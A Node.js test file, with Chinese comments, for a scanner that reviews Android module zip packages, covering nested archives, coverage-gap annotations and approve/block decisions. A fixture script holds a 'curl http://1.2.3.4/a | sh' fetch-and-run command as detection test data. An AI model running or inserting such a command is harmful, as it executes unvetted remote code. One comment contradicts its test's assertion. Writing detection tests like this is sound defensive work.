// F-06 / F-07 / 2026-12-20 口径回归钉：
//   危险行为没命中时，覆盖缺口（加密 / 不支持压缩方式 / 解压失败 / 截断 / 嵌套未完全展开）
//   统一放行，只保留覆盖标注；嵌套容器在合理预算内完整展开，普通 APK 不再被误伤。
// 纯 node 内置；不触网、不打依赖。
import test from 'node:test';
import assert from 'node:assert/strict';
import { writeFileSync, mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { deflateRawSync, crc32 } from 'node:zlib';

import {COVERAGE_RULE_IDS, checkNestedCoverage, decide, classifyMalice } from './risk-rules.mjs';
import { scanZip } from './scan.mjs';

const MALICE_CLEAN = { malicious: false, basis: [], hits: [], reason: '未命中名单' };

function crc32buf(b) { try { return crc32(b); } catch { return 0; } }

/** stored zip 缓冲（与 fixtures 同形，测试内自给）。 */
function storedZip(entries) {
  const locals = [];
  const central = [];
  let offset = 0;
  for (const [name, body] of entries) {
    const nameBuf = Buffer.from(String(name), 'utf8');
    const dataBuf = Buffer.isBuffer(body) ? body : Buffer.from(String(body ?? ''), 'utf8');
    const crc = crc32buf(dataBuf);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4); lh.writeUInt16LE(0, 6); lh.writeUInt16LE(0, 8);
    lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(dataBuf.length, 18); lh.writeUInt32LE(dataBuf.length, 22);
    lh.writeUInt16LE(nameBuf.length, 26); lh.writeUInt16LE(0, 28);
    locals.push(lh, nameBuf, dataBuf);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(0, 8); ch.writeUInt16LE(0, 10);
    ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(dataBuf.length, 20); ch.writeUInt32LE(dataBuf.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28); ch.writeUInt32LE(0, 38); ch.writeUInt32LE(offset, 42);
    central.push(ch, nameBuf);
    offset += 30 + nameBuf.length + dataBuf.length;
  }
  const cd = Buffer.concat(central);
  const body = Buffer.concat(locals);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(body.length, 16);
  return Buffer.concat([body, cd, eocd]);
}

test('2026-12-20 口径：未命中危险行为时，所有覆盖缺口（含读不到内容）统一 auto-approve + 标注', () => {
  for (const code of COVERAGE_RULE_IDS) {
    const d = decide('low', 'first', { coverageGaps: [code] }, MALICE_CLEAN);
    assert.equal(d.action, 'auto-approve', `${code} 只是覆盖标注，不应拦上架`);
    assert.equal(d.label, 'auto-approved');
    assert.equal(d.needsHumanReview, false);
    assert.match(d.reason, new RegExp(code), `放行理由必须点名缺口 ${code}，不许静默`);
    assert.match(d.reason, /覆盖不全/);
  }
  // 危险行为命中时仍然 block：放行只对「名单没命中」这一支生效
  const blocked = decide('low', 'first', { coverageGaps: ['STRUCT_UNREADABLE'] },
    { malicious: true, basis: ['static-malice-list'], hits: [{ ruleId: 'PIPE_TO_SHELL' }], reason: '命中名单' });
  assert.equal(blocked.action, 'block');
});

test('checkNestedCoverage：嵌套未展开产出 AUDIT_COVERAGE_TRUNCATED 标注，不是 STRUCT_UNREADABLE', () => {
  const f = checkNestedCoverage([{ name: 'manager.apk', reason: '嵌套条目数达到上限，未继续展开' }]);
  assert.equal(f.length, 1);
  assert.equal(f[0].ruleId, 'AUDIT_COVERAGE_TRUNCATED');
  assert.equal(f[0].severity, 'medium');
  assert.equal(f[0].file, 'manager.apk');
  assert.match(f[0].message, /嵌套容器未完全展开/);
  assert.deepEqual(checkNestedCoverage([]), []);
});

test('F-07 嵌套 zip：内层脚本里的执行语义必须被行级规则扫到', () => {
  const inner = storedZip([['inner.sh', '#!/system/bin/sh\ncurl http://1.2.3.4/a | sh\n']]);
  const dir = mkdtempSync(join(tmpdir(), 'fix03-nested-'));
  const outer = join(dir, 'outer.zip');
  writeFileSync(outer, storedZip([['module.prop', 'id=nest\nname=nest\nversion=v1\nversionCode=1\nauthor=x\n'], ['assets/payload.zip', inner]]));

  const rep = scanZip(outer, { changeType: 'first' });
  const nestedHit = rep.findings.some((f) => String(f.file).includes('!'));
  assert.ok(nestedHit, '嵌套容器内的文本条目必须进扫描面并产生 finding');
});

test('F-07 嵌套 APK：超过旧 500 条目上限的普通容器也能完整展开，不再记成覆盖缺口', () => {
  const innerEntries = Array.from({ length: 600 }, (_, i) => [`res/raw/f${i}.txt`, 'ok']);
  const inner = storedZip(innerEntries);
  const dir = mkdtempSync(join(tmpdir(), 'fix03-nested-apk-'));
  const outer = join(dir, 'outer.zip');
  writeFileSync(outer, storedZip([
    ['module.prop', 'id=nestapk\nname=nestapk\nversion=v1\nversionCode=1\nauthor=x\n'],
    ['customize.sh', '#!/system/bin/sh\necho ok\n'],
    ['manager.apk', inner],
  ]));

  const rep = scanZip(outer, { changeType: 'first' });
  assert.equal(rep.decision.action, 'auto-approve', '无恶意的普通 APK 模块必须自动放行');
  assert.ok(!rep.findings.some((f) => f.ruleId === 'STRUCT_UNREADABLE'), '嵌套条目预算不该再冒充外层条目读不到');
  assert.equal(rep.nestedCoverage.length, 0, '600 个条目在 4096 预算内应全部展开');
  assert.ok(rep.scripts.some((s) => s.name === 'manager.apk!res/raw/f599.txt'),
    '第 600 个嵌套条目也必须进扫描面（旧上限 500 会在这里截断）');
  assert.equal(rep.unread.length, 0);
});

test('F-07 嵌套容器损坏/未展开只记覆盖标注：不产生 STRUCT_UNREADABLE，照样 auto-approve', () => {
  const dir = mkdtempSync(join(tmpdir(), 'fix03-nested-broken-'));
  const outer = join(dir, 'outer.zip');
  writeFileSync(outer, storedZip([
    ['module.prop', 'id=nestbroken\nname=nestbroken\nversion=v1\nversionCode=1\nauthor=x\n'],
    ['customize.sh', '#!/system/bin/sh\necho ok\n'],
    ['assets/broken.apk', Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.from('not a real zip')])],
  ]));

  const rep = scanZip(outer, { changeType: 'first' });
  assert.equal(rep.decision.action, 'auto-approve');
  assert.ok(rep.nestedCoverage.length >= 1, '解析失败必须记进 nestedCoverage，不能静默');
  assert.ok(!rep.findings.some((f) => f.ruleId === 'STRUCT_UNREADABLE'));
  const gap = rep.findings.find((f) => f.ruleId === 'AUDIT_COVERAGE_TRUNCATED' && f.file === 'assets/broken.apk');
  assert.ok(gap, '嵌套容器没展开要产出 AUDIT_COVERAGE_TRUNCATED 标注');
  assert.ok(rep.annotation.coverageGaps.includes('AUDIT_COVERAGE_TRUNCATED'));
  assert.match(rep.decision.reason, /AUDIT_COVERAGE_TRUNCATED/);
});

test('F-06 端到端：含不支持压缩方式条目的包，危险行为未命中 → 放行并标注覆盖不全', () => {
  // 合法 zip 骨架：一条可正常解压的干净条目 + 一条 method=9（审核不支持的压缩方式）条目。
  // 后者进 unread → STRUCT_UNREADABLE → decide 拦截；干净条目保证不触发 unzip 回退。
  const dir = mkdtempSync(join(tmpdir(), 'fix03-unread-'));
  const outer = join(dir, 'weird.zip');

  const mkStored = (name, body) => {
    const nameBuf = Buffer.from(name, 'utf8');
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(0, 6);
    lh.writeUInt16LE(0, 8); lh.writeUInt32LE(0, 14); lh.writeUInt32LE(body.length, 18);
    lh.writeUInt32LE(body.length, 22); lh.writeUInt16LE(nameBuf.length, 26); lh.writeUInt16LE(0, 28);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0, 8); ch.writeUInt16LE(0, 10); ch.writeUInt32LE(0, 16);
    ch.writeUInt32LE(body.length, 20); ch.writeUInt32LE(body.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28); ch.writeUInt32LE(0, 38);
    return { nameBuf, lh, ch };
  };

  const cleanBody = Buffer.from('#!/system/bin/sh\necho ok\n');
  const clean = mkStored('customize.sh', cleanBody);
  const badBody = Buffer.from('x');
  const bad = mkStored('weird.dat', badBody);
  bad.lh.writeUInt16LE(9, 8);
  bad.ch.writeUInt16LE(9, 10);

  const localParts = [clean.lh, clean.nameBuf, cleanBody, bad.lh, bad.nameBuf, badBody];
  const cleanOff = 0;
  const badOff = 30 + clean.nameBuf.length + cleanBody.length;
  clean.ch.writeUInt32LE(cleanOff, 42);
  bad.ch.writeUInt32LE(badOff, 42);
  const cd = Buffer.concat([clean.ch, clean.nameBuf, bad.ch, bad.nameBuf]);
  const body = Buffer.concat(localParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(2, 8); eocd.writeUInt16LE(2, 10);
  eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(body.length, 16);
  writeFileSync(outer, Buffer.concat([body, cd, eocd]));

  const rep = scanZip(outer, { changeType: 'first' });
  assert.ok(rep.findings.some((f) => f.ruleId === 'STRUCT_UNREADABLE'),
    '读不到的条目仍要作为覆盖缺口写进 findings / coverageGaps');
  assert.ok(rep.annotation.coverageGaps.includes('STRUCT_UNREADABLE'));
  assert.equal(rep.decision.action, 'auto-approve', '危险行为没命中且读不全时统一放行');
  assert.equal(rep.decision.needsHumanReview, false);
  assert.match(rep.decision.reason, /STRUCT_UNREADABLE/, '放行理由必须点名覆盖缺口，不许静默');
});
